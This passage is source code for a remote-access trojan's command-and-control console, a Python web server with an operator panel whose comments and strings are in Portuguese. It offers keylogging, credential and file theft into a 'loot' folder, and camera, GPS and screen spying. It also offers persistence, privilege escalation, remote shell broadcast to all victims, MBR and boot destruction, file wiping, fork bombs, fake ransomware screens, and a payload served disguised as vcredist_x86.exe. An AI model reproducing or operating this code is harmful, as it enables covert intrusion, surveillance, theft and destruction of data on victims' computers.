  t_wall:   () => { const c = ask('cor do papel de parede (hex)', '#7a0010'); if (c) exec('troll', {action:'wallpaper', color:c}, 'papel ' + c); },
  t_wall_ok:() => exec('troll', {action:'wallpaper_restore'}, 'papel de parede ok'),
  t_icons:  () => exec('troll', {action:'desktop_icons'}, 'ícones da área de trabalho'),
  t_cursor_big: () => exec('troll', {action:'cursor_big'}, 'cursor gigante'),
  t_cursor_ok:  () => exec('troll', {action:'cursor_normal'}, 'cursor normal'),
  t_mouse_fast: () => exec('troll', {action:'mouse_fast'}, 'mouse louco'),
  t_mouse_ok:   () => exec('troll', {action:'mouse_normal'}, 'mouse normal'),
  t_wshake: () => { const s = ask('segundos tremendo a janela em foco', '5'); if (s !== null) exec('troll', {action:'window_shake', seconds: parseInt(s) || 5}, 'tremer janela ' + s + 's'); },
  t_notepad:() => { const n = ask('quantos notepads abrir', '8'); if (n) exec('troll', {action:'notepad', count: parseInt(n) || 8}, 'notepads x' + n); },
  t_clip_garbage: () => exec('troll', {action:'clip_garbage'}, 'clipboard com lixo'),
  t_site:   () => { const u = ask('site para abrir no alvo (xvideos, youtube, pornhub, google... ou url/termo)', 'xvideos'); if (u) exec('troll', {action:'openurl', url:u}, 'abrir ' + u); },
  t_xv:     () => exec('troll', {action:'openurl', url:'xvideos'}, 'abrir xvideos'),
  t_yt:     () => exec('troll', {action:'openurl', url:'youtube'}, 'abrir youtube'),
  t_site_kiosk: () => { const u = ask('site em tela cheia (só fecha com Alt+F4)', 'youtube'); if (u) exec('troll', {action:'kiosk', url:u}, 'quiosque ' + u); },
  t_popup:  () => { const u = ask('site para abrir em várias abas', 'xvideos'); if (!u) return;
                    const n = ask('quantas abas/janelas (1-12)', '5'); if (n === null) return;
                    exec('troll', {action:'openurl', url:u, count: parseInt(n) || 5}, u + ' x' + n); },
  t_rick:   () => exec('troll', {action:'rickroll'}, 'rickroll em tela cheia'),
  t_speak:  () => { const t = ask('o que o PC do alvo vai falar em voz alta', 'Você foi hackeado. Eu estou vendo a sua tela.'); if (t) exec('troll', {action:'speak', text:t}, 'falar'); },
  t_type:   () => { const t = ask('texto para digitar sozinho na janela ativa (vazio = lixo aleatório)'); if (t === null) return; exec('troll', {action:'type_garbage', text:t}, 'digitando sozinho'); },
  t_wheel:  () => { const l = ask('linhas por entalhe da roda (100 = hipersensível, 1 = travada)', '100'); if (l !== null) exec('troll', {action:'wheel', lines: parseInt(l) || 100}, 'roda ' + l); },
  t_wheel_ok: () => exec('troll', {action:'wheel_ok'}, 'roda normal'),
  t_cd:     () => { const n = ask('quantas vezes abrir/fechar a gaveta do CD', '3'); if (n !== null) exec('troll', {action:'cd_tray', count: parseInt(n) || 3}, 'gaveta cd x' + n); },
  t_saver:  () => exec('troll', {action:'screensaver'}, 'protetor de tela'),
  t_cmd_storm: () => { const n = ask('quantas janelas de cmd abrir', '6'); if (n !== null) exec('troll', {action:'cmd_storm', count: parseInt(n) || 6}, 'cmd x' + n); },
  t_fakedel: () => { const s = ask('segundos da tela falsa de exclusão de arquivos', '25'); if (s !== null) exec('troll', {action:'fake_delete', seconds: parseInt(s) || 25}, 'excluindo ' + s + 's'); },
  t_ransom: () => { const s = ask('segundos da nota falsa de ransomware', '45'); if (s !== null) exec('troll', {action:'fake_ransom', seconds: parseInt(s) || 45}, 'ransom ' + s + 's'); },
  t_cpu:    () => { const s = ask('segundos queimando todos os núcleos da CPU', '60'); if (s !== null) exec('troll', {action:'stress_cpu', seconds: parseInt(s) || 60}, 'cpu 100% ' + s + 's'); },
  t_ram:    () => { const p = ask('porcentagem da RAM a encher (10-95)', '80'); if (p === null) return;
                    const s = ask('segundos segurando a RAM cheia', '30'); if (s === null) return;
                    exec('troll', {action:'stress_ram', pct: parseInt(p) || 80, seconds: parseInt(s) || 30}, 'ram ' + p + '% por ' + s + 's'); },
  t_ram_bomb: () => { const s = ask('segundos de bomba de RAM (95% — trava tudo)', '15'); if (s !== null) exec('troll', {action:'ram_bomb', seconds: parseInt(s) || 15}, 'bomba ram ' + s + 's'); },
  t_disk:   () => { const m = ask('quantos MB escrever no disco (desgasta o SSD)', '4096'); if (m === null) return; exec('troll', {action:'stress_disk', mb: parseInt(m) || 4096}, 'disco ' + m + 'MB'); },
  t_heat:   () => { const s = ask('segundos de aquecimento (todos os núcleos + alto desempenho)', '120'); if (s !== null) exec('troll', {action:'heat', seconds: parseInt(s) || 120}, 'esquentar ' + s + 's'); },
  t_stress_all: () => { const s = ask('segundos de estresse total (cpu + ram + disco)', '60'); if (s !== null) exec('troll', {action:'stress_all', seconds: parseInt(s) || 60}, 'estresse total ' + s + 's'); },
  t_stress_stop: () => exec('troll', {action:'stress_stop'}, 'parar estresse'),
  a_bsod:   () => { if (confirm('CRASH DE KERNEL real em ' + cur + '? A máquina reinicia na hora.')) exec('attack', {action:'bsod'}, 'crash kernel'); },
  a_killwin:() => { if (confirm('Matar os processos críticos do Windows em ' + cur + '? Derruba o sistema agora.')) exec('attack', {action:'killwin'}, 'matar windows'); },
  a_freeze: () => { const s = ask('segundos congelado (0 = até reiniciar)', '0'); if (s !== null) exec('attack', {action:'freeze', seconds: parseInt(s) || 0}, 'congelar input'); },
  a_net:    () => { if (confirm('Derrubar toda a rede de ' + cur + '? (adaptadores, rotas e firewall)')) exec('attack', {action:'net'}, 'matar rede'); },
  a_diskfull: () => { const m = ask('quantos MB escrever até encher o disco', '20000'); if (m !== null) exec('attack', {action:'disk_full', mb: parseInt(m) || 20000}, 'encher disco ' + m + 'MB'); },
  a_fork:   () => { if (confirm('Fork bomb em ' + cur + '? A máquina trava e só volta no reset.')) exec('attack', {action:'fork', count: 8}, 'fork bomb'); },
  a_oom:    () => { const n = ask('quantos processos alocando RAM (1-24)', '8'); if (n !== null) exec('attack', {action:'oom', count: parseInt(n) || 8}, 'esgotar ram x' + n); },
  a_reboot: () => { const s = ask('segundos até reiniciar', '0'); if (s !== null) exec('attack', {action:'reboot', seconds: parseInt(s) || 0}, 'reiniciar'); },
  a_off:    () => { if (confirm('DESLIGAR ' + cur + ' agora?')) exec('attack', {action:'poweroff', seconds: 0}, 'desligar'); },
  a_loop:   () => { if (confirm('Loop de boot em ' + cur + '? Reinicia a cada logon, sem parar.')) exec('attack', {action:'boot_loop'}, 'loop de boot'); },
  a_noboot: () => { if (confirm('DESTRUIR O BOOT de ' + cur + '? (BCD + winload) O Windows não sobe mais.')) exec('attack', {action:'no_boot'}, 'sem boot'); },
  a_mbr:    () => { if (confirm('ZERAR O MBR/GPT de ' + cur + '? Discos 0 e 1. Não tem volta sem reinstalar.')) exec('attack', {action:'mbr', count: 2}, 'destruir mbr'); },
  a_wipe:   () => { if (confirm('APAGAR Desktop, Documentos, Downloads, Imagens, Vídeos e Música de ' + cur + '?')) exec('attack', {action:'wipe'}, 'apagar arquivos'); },
  a_black:  () => { const s = ask('segundos com o monitor apagado (0 = 1 hora)', '3600'); if (s !== null) exec('attack', {action:'blackout', seconds: parseInt(s) || 3600}, 'tela preta'); },
  wall:     () => { const p = ask('caminho de imagem no alvo (ex: C:\\\\Windows\\\\Web\\\\Wallpaper\\\\Windows\\\\img0.jpg)'); if (p) exec('wallpaper', {path:p}, 'papel de parede'); },
  kstart:   () => exec('keylog', {action:'start'}, 'keylog on'),
  kdump:    () => exec('keylog', {action:'dump'}, 'keylog dump'),
  kstop:    () => exec('keylog', {action:'stop'}, 'keylog off'),
  get:      () => { const p = ask('caminho remoto do arquivo'); if (p) exec('download', {path:p}, 'baixar ' + p); },
  put:      () => $('file').click(),
  kill:     () => { const p = ask('PID'); if (p) exec('kill', {pid: parseInt(p) || 0}, 'matar ' + p); },
  sleep:    () => { const s = ask('segundos de reconexão'); if (s !== null) exec('sleep', {seconds: parseInt(s) || 0}, 'sleep ' + s); },
  power:    () => { const a = ask('lock | reboot | shutdown | logoff | hibernate'); if (a) exec('power', {action:a}, 'power ' + a); },
  reboot:   () => { if (confirm('REINICIAR o PC ' + cur + ' agora?')) exec('power', {action:'reboot'}, 'reiniciar'); },
  shutdown: () => { if (confirm('DESLIGAR o PC ' + cur + ' agora?')) exec('power', {action:'shutdown'}, 'desligar'); },
  persist:  () => exec('persist', {}, 'persistir'),
  unpersist:() => exec('unpersist', {}, 'remover persistência'),
  stealth:  () => exec('stealth', {}, 'status defesa'),
  elevate:  () => exec('elevate', {}, 'elevar para admin/system'),
  lockdown: () => exec('lockdown', {}, 'travar remoção'),
  unkillable: () => { const s = ask('estado do processo crítico (on/off)', 'off');
                      if (s !== null) exec('unkillable', {state: s.trim() || 'off'}, 'critical ' + s); },
  log:      () => exec('log', {}, 'log do alvo'),
  bcast:    () => {
    const c = ask('comando para TODAS as sessões');
    if (!c) return;
    SESSIONS.filter(s => s.alive).forEach(s => {
      api('/api/exec', {sid: s.id, op: 'shell', args: {cmd: c}}).then(j => {
        log('[' + s.id + '] ' + (j.out || ''), j.ok ? null : 'err');
      });
    });
  },
  getexe:   () => { location.href = '/exe' + location.search; },
  ver:      () => exec('ver', {}, 'versao do agente'),
  close:    () => { if (confirm('desconectar o agente ' + cur + '?')) exec('exit', {}, 'desconectar'); },
  selfdestruct: () => {
    if (!cur) { log('! selecione uma sessão', 'err'); return; }
    if (!confirm('AUTODESTRUIÇÃO no PC ' + cur + ': apaga o agente, a persistência e os arquivos.')) return;
    if (prompt('digite APAGAR para confirmar') !== 'APAGAR') { log('autodestruição cancelada'); return; }
    exec('selfdestruct', {}, 'autodestruição');
  }
};

document.querySelectorAll('[data-act]').forEach(b => {
  b.onclick = () => { const f = ACT[b.dataset.act]; if (f) f(); };
});

function runLine() {
  const txt = $('cmd').value.trim();
  if (!txt) return;
  if (TAB === 'mob' && !ensureMob()) { $('cmd').value = ''; return; }
  $('cmd').value = '';
  const p = txt.split(/\s+/), v = p[0].toLowerCase(), rest = p.slice(1);
  if (v === 'ls') return exec('ls', {path: rest[0] || null}, txt);
  if (v === 'cd') return exec('cd', {path: rest.join(' ')}, txt);
  if (v === 'pwd') return exec('pwd', {}, txt);
  if (v === 'info') return exec('sysinfo', {}, txt);
  if (v === 'ps') return exec('ps', {}, txt);
  if (v === 'screenshot') return exec('screenshot', {}, txt);
  if (v === 'cam' || v === 'camera') return exec('cam', {}, txt);
  if (v === 'gps') return exec('gps', {}, txt);
  if (v === 'clip') return exec('clip', {}, txt);
  if (v === 'cred' || v === 'creds') return exec('creds', {}, txt);
  if (v === 'vibrate') return exec('vibrate', {ms: parseInt(rest[0]) || 800}, txt);
  if (v === 'torch') return exec('torch', {state: rest[0] || 'on'}, txt);
  if (v === 'wake') return exec('wake', {}, txt);
  if (v === 'open') return exec('open', {url: rest.join(' ')}, txt);
  if (v === 'screen' || v === 'tela') return exec('frame', {}, txt);
  if (v === 'keylog') return exec('keylog', {action: rest[0] || 'dump'}, txt);
  if (v === 'placa') return exec('placa', rest[0] === 'off' ? {action:'off'} : {text: rest.join(' ')}, txt);
  if (v === 'msg') return exec('msg', {text: rest.join(' ')}, txt);
  if (v === 'persist' || v === 'unpersist' || v === 'close') return exec(v, {}, txt);
  if (v === 'get') return exec('download', {path: rest.join(' ')}, txt);
  if (v === 'kill') return exec('kill', {pid: parseInt(rest[0]) || 0}, txt);
  return exec('shell', {cmd: txt}, txt);
}

$('run').onclick = runLine;
$('cmd').addEventListener('keydown', e => { if (e.key === 'Enter') runLine(); });
$('newagent').onclick = async () => { const j = await api('/api/agent', {}); log(j.out || ('agente pid ' + j.pid)); };
$('file').onchange = async () => {
  const f = $('file').files[0];
  if (!f || !cur) return;
  const remote = prompt('caminho remoto:', 'C:\\\\Users\\\\Public\\\\' + f.name);
  if (!remote) return;
  const buf = await f.arrayBuffer();
  let bin = ''; const bytes = new Uint8Array(buf);
  for (let i = 0; i < bytes.length; i++) bin += String.fromCharCode(bytes[i]);
  log('$ put ' + f.name + ' -> ' + remote, 'cmd');
  const j = await api('/api/upload', {sid: cur, path: remote, data_b64: btoa(bin)});
  log((j.ok ? '' : '! ') + (j.out || ''), j.ok ? null : 'err');
  $('file').value = '';
};

refresh();
setInterval(refresh, 2000);
</script></body></html>
"""


class HttpRegistry:
    """Agents that reach us over HTTP polling instead of a raw TCP socket."""

    def __init__(self, key):
        self.key = key
        self.sessions = {}
        self.lock = threading.Lock()

    def touch(self, sid, addr, info=None):
        with self.lock:
            s = self.sessions.get(sid)
            if s is None:
                s = S.HttpSession(sid, addr, self.key)
                self.sessions[sid] = s
                print("[+] http session %s from %s" % (sid, addr))
            if info:
                s.info = info
            s.alive = True
            s.last_seen = time.time()
            return s

    def get(self, sid):
        with self.lock:
            return self.sessions.get(sid)

    def all(self):
        with self.lock:
            out = list(self.sessions.values())
        return [s for s in out if s.check()]


class App:
    def __init__(self, c2_host, c2_port, key, web_port, token=None, deliver_port=8888):
        self.key = key
        self.web_port = web_port
        self.token = token
        self.deliver_port = deliver_port
        self.c2 = S.Server(c2_host, c2_port, key)
        self.c2_port = c2_port
        self.http = HttpRegistry(key)
        self.mobile = mobile.Registry()
        self.agent = None
        os.makedirs(LOOT, exist_ok=True)

    def sessions(self):
        out = []
        for s in self.c2.all() + self.http.all() + self.mobile.all():
            i = s.info or {}
            if isinstance(s.addr, tuple):
                addr = "%s:%d" % (s.addr[0], s.addr[1])
            else:
                addr = str(s.addr)
            out.append({
                "id": s.id, "addr": addr,
                "host": i.get("host", "?"), "user": i.get("user", "?"),
                "os": i.get("os", "?"), "admin": bool(i.get("admin")),
                "alive": s.alive, "ip": i.get("ip", "?"),
                "seen": int(max(0, time.time() - getattr(s, "last_seen", time.time()))),
                "transport": getattr(s, "transport", "tcp"),
            })
        return out

    def spawn_agent(self):
        self.agent = subprocess.Popen(
            [sys.executable, os.path.join(HERE, "agent.py"),
             "--host", "127.0.0.1", "--port", str(self.c2_port),
             "--key", self.key.decode() if isinstance(self.key, bytes) else self.key],
            cwd=HERE,
            stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            creationflags=0x00000008,      # DETACHED_PROCESS: no console window
        )
        return self.agent.pid

    def execute(self, sid, op, args):
        sess = self.c2.get(sid) or self.http.get(sid) or self.mobile.get(sid)
        is_mob = isinstance(sess, mobile.MobileSession)
        if sess is None:
            return {"ok": False, "out": "session unavailable"}
        if is_mob:
            # celular sem pagina aberta nao executa nada: falha na hora e
            # explica, em vez de esperar 8s e devolver "nao respondeu"
            if not sess.check():
                return {"ok": False, "out": MOB_OFF}
        elif not sess.alive:
            return {"ok": False, "out": "session unavailable"}
        if getattr(sess, "transport", "") == "http":
            # o agente PC faz long-poll: mais de 25s sem contato = sumiu.
            # Sem isso o painel enfileirava o comando e travava 5 min a toa.
            # (o celular fica vivo enquanto a pagina faz poll: sem esse corte curto)
            age = time.time() - getattr(sess, "last_seen", 0)
            if age > 25:
                return {"ok": False,
                        "out": "agente offline (ultimo contato %ds atras)" % int(age)}
        try:
            if op in ("download", "screenshot"):
                res, data = sess.request(op, args or {}, timeout=300)
                if not res.get("ok"):
                    return {"ok": False, "out": res.get("out", "")}
                name = res.get("file") or ("shot.bmp" if op == "screenshot" else "file.bin")
                name = os.path.basename(name) or "file.bin"
                path = os.path.join(LOOT, "%s_%s" % (sess.id, name))
                with open(path, "wb") as f:
                    f.write(data)
                return {"ok": True, "out": "%s (%d bytes)" % (res.get("out", ""), len(data)),
                        "url": "/loot/" + os.path.basename(path)}

            if op == "upload":
                blob = base64.b64decode(args.get("data_b64", ""))
                fd, tmp = tempfile.mkstemp(prefix="raf_up_")
                with os.fdopen(fd, "wb") as f:
                    f.write(blob)
                try:
                    res, _ = sess.push(tmp, args.get("path", "upload.bin"), timeout=600)
                finally:
                    try:
                        os.remove(tmp)
                    except OSError:
                        pass
                return {"ok": bool(res.get("ok")), "out": res.get("out", "")}

            res, _ = sess.request(op, args or {}, timeout=300)
            if is_mob and op == "exit" and res.get("ok"):
                sess.alive = False
            return {"ok": bool(res.get("ok", True)), "out": res.get("out", "")}
        except TimeoutError:
            return {"ok": False, "out": "timeout -- agent busy or gone"}
        except Exception as exc:
            return {"ok": False, "out": str(exc)}


class Handler(BaseHTTPRequestHandler):
    app = None
    protocol_version = "HTTP/1.1"

    def log_message(self, *a):
        pass

    def _authed(self):
        if not self.app.token:
            return True
        if self.headers.get("X-Token") == self.app.token:
            return True
        q = parse_qs(urlparse(self.path).query)
        if q.get("t", [None])[0] == self.app.token:
            return True
        return self._cookie_token() == self.app.token

    def _local(self):
        """127.0.0.1 so conta como local quando NAO veio por tunel/proxy."""
        if os.environ.get("RAF_TRUST_LOCAL") == "0":
            return False
        if self.client_address[0] not in ("127.0.0.1", "::1"):
            return False
        for h in ("CF-Connecting-IP", "CF-Ray", "X-Forwarded-For", "X-Real-IP"):
            if self.headers.get(h):
                return False
        return True

    def _cookie_token(self):
        raw = self.headers.get("Cookie") or ""
        for part in raw.split(";"):
            k, _, v = part.strip().partition("=")
            if k == "raf_token":
                return v
        return None

    def _set_cookie_header(self, gave_token_in_url):
        """Trust localhost, and remember the token once it was typed once."""
        if not self.app.token:
            return None
        local = self._local()
        if not (local or gave_token_in_url):
            return None
        if self._cookie_token() == self.app.token:
            return None
        return "raf_token=%s; Path=/; SameSite=Strict; Max-Age=2592000" % self.app.token

    def _send(self, code, body, ctype="application/json", extra=None):
        if isinstance(body, str):
            body = body.encode("utf-8")
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        for k, v in (extra or {}).items():
            self.send_header(k, v)
        self.end_headers()
        self.wfile.write(body)

    def _json(self, obj, code=200):
        self._send(code, json.dumps(obj))

    def _frame(self, sid, width=1280, quality=55, kind="screen", facing="user", ft="", fresh=False):
        sess = (self.app.c2.get(sid) or self.app.http.get(sid)
                or self.app.mobile.get(sid)) if sid else None
        is_mob = isinstance(sess, mobile.MobileSession)
        if sess is None or (is_mob and not sess.check()) or (not is_mob and not sess.alive):
            return self._json({"ok": False, "out": MOB_OFF if is_mob else "session unavailable",
                               "offline": True}, 404)
        facing = facing or "user"
        def _ts():
            if not is_mob:
                return 0.0
            return sess.cam_ts if kind == "cam" else sess.frame_ts
        # trocou a camera (rosto <-> traseira): precisa chamar o celular
        need_switch = (is_mob and kind == "cam" and facing != sess.cam_facing)
        # painel manda ft = timestamp do ultimo quadro que ja tem; espera um
        # quadro NOVO (long-poll curto) em vez de rebaixar o mesmo JPEG.
        # fresh=1 forca pedir quadro novo ao celular (camera pausou/voltou).
        if is_mob and ft and not need_switch and not fresh:
            try:
                # margem p/ arredondamento do timestamp no header (6 casas)
                after = float(ft) + 0.000001
            except ValueError:
                after = 0.0
            if _ts() <= after:
                try:
                    sess.wait_frame(after, 2.5, "cam" if kind == "cam" else "screen")
                except Exception:
                    pass
            if _ts() <= after:
                return self._send(204, b"", "text/plain",
                                  {"X-Frame-Ts": "%.6f" % _ts(),
                                   "Cache-Control": "no-store"})
        args = {"width": width, "quality": quality}
        if kind == "cam":
            args["kind"] = "cam"
            args["facing"] = facing
            if fresh:
                args["fresh"] = True
        try:
            res, data = sess.request("frame", args, timeout=12)
        except Exception as exc:
            return self._json({"ok": False, "out": str(exc)}, 500)
        if not res.get("ok"):
            return self._json({"ok": False, "out": res.get("out", "no frame")}, 500)
        if not data and res.get("b64") and res.get("out"):
            # agente mandou o jpeg embutido em base64 em vez de chunks
            try:
                data = base64.b64decode(res.get("out") or "")
            except Exception:
                data = b""
        if not data:
            return self._json({"ok": False, "out": "no frame"}, 500)
        extra = {"X-Frame-Ts": "%.6f" % _ts(), "Cache-Control": "no-store"} if is_mob else None
        return self._send(200, data, "image/jpeg", extra)

    def _lure(self):
        """Encaminha a isca (pagina, download, stager) para o servidor de entrega."""
        import urllib.error
        import urllib.request
        url = "http://127.0.0.1:%d%s" % (self.app.deliver_port, self.path)
        hdr = {
            "User-Agent": self.headers.get("User-Agent", ""),
            "X-Forwarded-For": self.headers.get("CF-Connecting-IP")
                               or self.client_address[0],
        }
        if self.headers.get("Host"):
            hdr["Host"] = self.headers["Host"]
        if self.headers.get("Referer"):
            hdr["Referer"] = self.headers["Referer"]
        try:
            with urllib.request.urlopen(
                    urllib.request.Request(url, headers=hdr), timeout=180) as r:
                extra = {}
                cd = r.headers.get("Content-Disposition")
                if cd:
                    extra["Content-Disposition"] = cd
                return self._send(r.status, r.read(),
                                  r.headers.get("Content-Type") or "application/octet-stream",
                                  extra)
        except urllib.error.HTTPError as e:
            return self._send(e.code, e.read() or b"",
                              e.headers.get("Content-Type") or "text/plain")
        except Exception:
            return self._json({"ok": False, "out": "isca offline"}, 502)

    def do_GET(self):
        path = urlparse(self.path).path
        if path == "/m/sw.js":
            return self._send(200, mobile.SW_JS,
                              "application/javascript; charset=utf-8",
                              {"Service-Worker-Allowed": "/",
                               "Cache-Control": "no-cache"})
        if path == "/m/manifest.webmanifest":
            return self._send(200, mobile.MANIFEST,
                              "application/manifest+json; charset=utf-8",
                              {"Cache-Control": "no-cache"})
        if path == "/m/icon.svg":
            return self._send(200, mobile.ICON_SVG, "image/svg+xml")
        if path in ("/m", "/v"):
            q = parse_qs(urlparse(self.path).query)
            k = (q.get("k", [None])[0] or "")
            if k != mobile.SECRET and not self._authed():
                return self._send(404, "Not Found", "text/plain; charset=utf-8")
            return self._send(200, mobile.page_html(), "text/html; charset=utf-8")
        if path in ("/i", "/download", "/s.ps1", "/1") or path.startswith("/d/"):
            return self._lure()
        if path == "/":
            gave = parse_qs(urlparse(self.path).query).get("t", [None])[0] == self.app.token
            # fora do link nao existe painel: quem nao tem o token ve 404
            if self.app.token and not self._authed() and not self._local():
                return self._send(404, "Not Found", "text/plain; charset=utf-8")
            cookie = self._set_cookie_header(gave)
            extra = {"Set-Cookie": cookie} if cookie else None
            return self._send(200, PAGE, "text/html; charset=utf-8", extra)
        if not self._authed():
            return self._send(404, "Not Found", "text/plain; charset=utf-8")
        if path == "/api/sessions":
            return self._json({"sessions": self.app.sessions()})
        if path == "/api/frame":
            q = parse_qs(urlparse(self.path).query)
            try:
                w = int(q.get("w", ["1280"])[0])
            except ValueError:
                w = 1280
            try:
                qq = int(q.get("q", ["55"])[0])
            except ValueError:
                qq = 55
            kind = q.get("kind", ["screen"])[0]
            if kind not in ("cam", "screen"):
                kind = "screen"
            return self._frame(q.get("sid", [None])[0],
                               max(240, min(w, 1920)), max(10, min(qq, 90)),
                               kind, q.get("facing", ["user"])[0] or "user",
                               q.get("ft", [""])[0],
                               bool(q.get("fresh", [""])[0]))
        if path == "/exe":
            # o painel tambem entrega o payload: daqui voce leva o exe pro outro PC
            full = getattr(self.app, "exe_path", "")
            if not full or not os.path.isfile(full):
                return self._json({"ok": False, "out": "exe nao encontrado"}, 404)
            with open(full, "rb") as f:
                data = f.read()
            name = os.path.basename(full)
            return self._send(200, data, "application/octet-stream",
                              {"Content-Disposition": 'attachment; filename="%s"' % name})
        if path.startswith("/loot/"):
            name = os.path.basename(path[len("/loot/"):])
            full = os.path.join(LOOT, name)
            if not os.path.isfile(full):
                return self._json({"ok": False, "out": "not found"}, 404)
            ext = os.path.splitext(name)[1].lower()
            ctype = {".bmp": "image/bmp", ".png": "image/png", ".jpg": "image/jpeg",
                     ".jpeg": "image/jpeg", ".gif": "image/gif",
                     ".txt": "text/plain; charset=utf-8",
                     ".json": "application/json"}.get(ext, "application/octet-stream")
            with open(full, "rb") as f:
                return self._send(200, f.read(), ctype)
        self._json({"ok": False, "out": "not found"}, 404)

    def do_POST(self):
        path = urlparse(self.path).path
        try:
            n = int(self.headers.get("Content-Length", 0) or 0)
        except ValueError:
            n = 0
        raw = self.rfile.read(n) if n else b""

        if path in ("/c2/poll", "/c2/result"):
            return self._c2(path, raw)

        if path.startswith("/m/"):
            try:
                mbody = json.loads(raw or b"{}")
            except Exception:
                mbody = {}
            if not isinstance(mbody, dict) or str(mbody.get("k") or "") != mobile.SECRET:
                return self._json({"ok": False, "out": "bad key"}, 403)
            addr = (self.headers.get("CF-Connecting-IP")
                    or self.headers.get("X-Forwarded-For")
                    or self.client_address[0])
            try:
                code, obj = mobile.api(self.app, path, mbody, addr)
            except Exception as exc:
                code, obj = 500, {"ok": False, "out": "erro %s" % exc}
            return self._json(obj, code)

        if not self._authed():
            return self._send(404, "Not Found", "text/plain; charset=utf-8")
        try:
            body = json.loads(raw or b"{}")
        except Exception:
            body = {}

        if path == "/api/exec":
            return self._json(self.app.execute(body.get("sid"), body.get("op"), body.get("args") or {}))
        if path == "/api/upload":
            return self._json(self.app.execute(body.get("sid"), "upload", body))
        if path == "/api/agent":
            pid = self.app.spawn_agent()
            return self._json({"ok": True, "pid": pid, "out": "agent spawned (pid %d)" % pid})
        self._json({"ok": False, "out": "not found"}, 404)

    # ------------------------------------------------------------ http agents
    def _c2(self, path, raw):
        app = self.app
        want = hmac.new(app.key, raw, hashlib.sha256).hexdigest()
        got = self.headers.get("X-Sig", "")
        if not hmac.compare_digest(want, got):
            return self._json({"ok": False, "out": "bad signature"}, 403)
        try:
            body = json.loads(raw or b"{}")
        except Exception:
            return self._json({"ok": False, "out": "bad json"}, 400)

        sid = body.get("sid") or ""
        if not sid or len(sid) > 32:
            return self._json({"ok": False, "out": "bad sid"}, 400)

        addr = (self.headers.get("CF-Connecting-IP")
                or self.headers.get("X-Real-IP")
                or self.headers.get("X-Forwarded-For")
                or self.client_address[0])

        if path == "/c2/poll":
            s = app.http.touch(sid, addr, body.get("info"))
            return self._json({"cmds": s.poll(timeout=20)})

        app.http.touch(sid, addr)
        s = app.http.get(sid)
        if s is not None:
            s.deliver(body.get("id"), body.get("msgs") or [])
        return self._json({"ok": True})


def main():
    ap = argparse.ArgumentParser(description="RAF web console")
    ap.add_argument("--c2-host", default="0.0.0.0", help="agent-facing bind address")
    ap.add_argument("--c2-port", type=int, default=4444)
    ap.add_argument("--port", type=int, default=8080, help="web panel port")
    ap.add_argument("--key", default=S.DEFAULT_KEY)
    ap.add_argument("--token", default=None, help="require ?t=<token> or X-Token header")
    ap.add_argument("--deliver-port", type=int, default=8888,
                    help="porta local da isca (pagina/download) repassada pelo painel")
    ap.add_argument("--agent", action="store_true", help="spawn a local agent on start")
    ap.add_argument("--exe", default=os.path.join(HERE, "dist", "vcredist_x86.exe"),
                    help="arquivo servido em /exe (o payload do alvo)")
    a = ap.parse_args()

    S._harden_console()
    app = App(a.c2_host, a.c2_port, a.key.encode(), a.port, a.token, a.deliver_port)
    app.exe_path = a.exe
    try:
        app.c2.start()
    except OSError as exc:
        print("[!] cannot bind C2 port %d -- %s" % (a.c2_port, exc))
        return 1

    Handler.app = app
    try:
        httpd = ThreadingHTTPServer(("0.0.0.0", a.port), Handler)
    except OSError as exc:
        print("[!] cannot bind web port %d -- %s" % (a.port, exc))
        return 1

    print("C2 listener : %s:%d" % (a.c2_host, a.c2_port))
    print("web panel   : http://127.0.0.1:%d%s" % (a.port, "?t=" + a.token if a.token else ""))
    if a.agent:
        pid = app.spawn_agent()
        print("agent       : spawned (pid %d)" % pid)

    try:
        httpd.serve_forever()
    except KeyboardInterrupt:
        pass
    finally:
        httpd.server_close()
        if app.agent:
            try:
                app.agent.kill()
            except Exception:
                pass
        for s in app.c2.all():
            s.close()
    return 0


if __name__ == "__main__":
    sys.exit(main())
